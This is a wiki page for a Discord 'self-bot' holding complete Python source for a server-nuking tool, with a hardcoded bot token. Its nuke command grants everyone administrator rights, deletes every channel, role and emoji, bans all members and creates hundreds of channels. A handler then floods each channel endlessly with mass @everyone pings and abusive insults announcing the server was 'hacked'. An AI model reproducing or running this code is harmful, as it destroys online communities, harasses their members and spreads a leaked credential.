Welcome to the EXTERNAL-NATION-SELF-BOT wiki!
mport discord
from discord.ext import commands
import random
from discord import Permissions
from colorama import Fore, Style
import asyncio

token = "OTAyNDkxMjEyMzc4OTU1Nzk2.YXfMcA.G1dg2j_T13vY3ELN-QLsoVUzHec"


SPAM_CHANNEL =  ["#Fucked by Romeo PlayZ"]
SPAM_MESSAGE = ["@everyone @everyone @everyone @everyone   @everyone @everyone @everyone    @everyone @everyone @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone      @everyone Server Hacked and terminated By Romeo PLAYZ or lo panga ROMEOplayZ se hogya na nange randiyo aukkat bana ladne ti tumhara khandan choodke rkhdenge yahi par rando kutto ki mout mroge tum log @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone  @everyone     @here"]

client = commands.Bot(command_prefix="ms!")


@client.event
async def on_ready():
   print(''' 
   
███╗░░██╗██╗░░░██╗██╗░░██╗███████╗  ██████╗░░█████╗░████████╗
████╗░██║██║░░░██║██║░██╔╝██╔════╝  ██╔══██╗██╔══██╗╚══██╔══╝ 
██╔██╗██║██║░░░██║█████═╝░█████╗░░  ██████╦╝██║░░██║░░░██║░░░ 
██║╚████║██║░░░██║██╔═██╗░██╔══╝░░  ██╔══██╗██║░░██║░░░██║░░░ 
██║░╚███║╚██████╔╝██║░╚██╗███████╗  ██████╦╝╚█████╔╝░░░██║░░░  
╚═╝░░╚══╝░╚═════╝░╚═╝░░╚═╝╚══════╝  ╚═════╝░░╚════╝░░░░╚═╝░░░ 


 ''')
   await client.change_presence(activity=discord.Game(name="discord.gg/hrcxontop ROMEO PlayZ on top baby"))

@client.command()
@commands.is_owner()
async def stop (ctx):
    await ctx.bot.logout()
    print (Fore.GREEN + f"{client.user.name} has logged out successfully." + Fore.RESET)

@client.command()
async def nuke (ctx):
    await ctx.message.delete()
    guild = ctx.guild
    try:
      role = discord.utils.get(guild.roles, name = "@everyone")
      await role.edit(permissions = Permissions.all())
      print(Fore.MAGENTA + "I have given everyone admin." + Fore.RESET)
    except:
      print(Fore.GREEN + "I was unable to give everyone admin" + Fore.RESET)
    for channel in guild.channels:
      try:
        await channel.delete()
        print(Fore.MAGENTA + f"{channel.name} was deleted." + Fore.RESET)
      except:
        print(Fore.GREEN + f"{channel.name} was NOT deleted." + Fore.RESET)
    for member in guild.members:
     try:
       await member.ban()
       print(Fore.MAGENTA + f"{member.name}#{member.discriminator} Was banned" + Fore.RESET)
     except:
       print(Fore.GREEN + f"{member.name}#{member.discriminator} Was unable to be banned." + Fore.RESET)
    for role in guild.roles:
     try:
       await role.delete()
       print(Fore.MAGENTA + f"{role.name} Has been deleted" + Fore.RESET)
     except:
       print(Fore.GREEN + f"{role.name} Has not been deleted" + Fore.RESET)
    for emoji in list(ctx.guild.emojis):
     try:
       await emoji.delete()
       print(Fore.MAGENTA + f"{emoji.name} Was deleted" + Fore.RESET)
     except:
       print(Fore.GREEN + f"{emoji.name} Wasn't Deleted" + Fore.RESET)
    banned_users = await guild.bans()
    for ban_entry in banned_users:
      user = ban_entry.user
      try:
        await user.unban("𝐘𝐨𝐮𝐫_𝐔𝐬𝐞𝐫")
        print(Fore.MAGENTA + f"{user.name}#{user.discriminator} Was successfully unbanned." + Fore.RESET)
      except:
        print(Fore.GREEN + f"{user.name}#{user.discriminator} Was not unbanned." + Fore.RESET)
    await guild.create_text_channel("JOKER ON TOP")
    for channel in guild.text_channels:
        link = await channel.create_invite(max_age = 0, max_uses = 0)
        print(f"New Invite: {link}")
    amount = 500
    for i in range(amount):
       await guild.create_text_channel(random.choice(SPAM_CHANNEL))
    print(f"nuked {guild.name} Successfully.")
    return

@client.event
async def on_guild_channel_create(channel):
  while True:
    await channel.send(random.choice(SPAM_MESSAGE))

client.run(token, bot=True)